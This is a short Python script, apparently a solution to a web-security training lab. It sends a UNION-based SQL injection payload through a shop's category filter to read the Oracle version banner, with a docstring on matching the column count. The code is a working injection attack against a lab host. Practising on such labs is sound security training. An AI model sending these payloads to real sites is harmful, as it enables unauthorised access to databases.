"""
! Always check how many columns are being returned by the original query. 
In this case, there are two columns, so we need to return two columns in our payload as well. We can use NULL for any columns that we don't care about. 
In this case, we only care about the banner column from the v$version table, which contains the version information of the database.
"""
import requests
session = requests.session()
base_url = "https://0a5100bf03a0f246806708f700210056.web-security-academy.net"
payload = "Gifts' UNION SELECT banner, NULL FROM v$version--"


response = session.get(base_url + '/filter/?category=' + payload)
print(response.text)
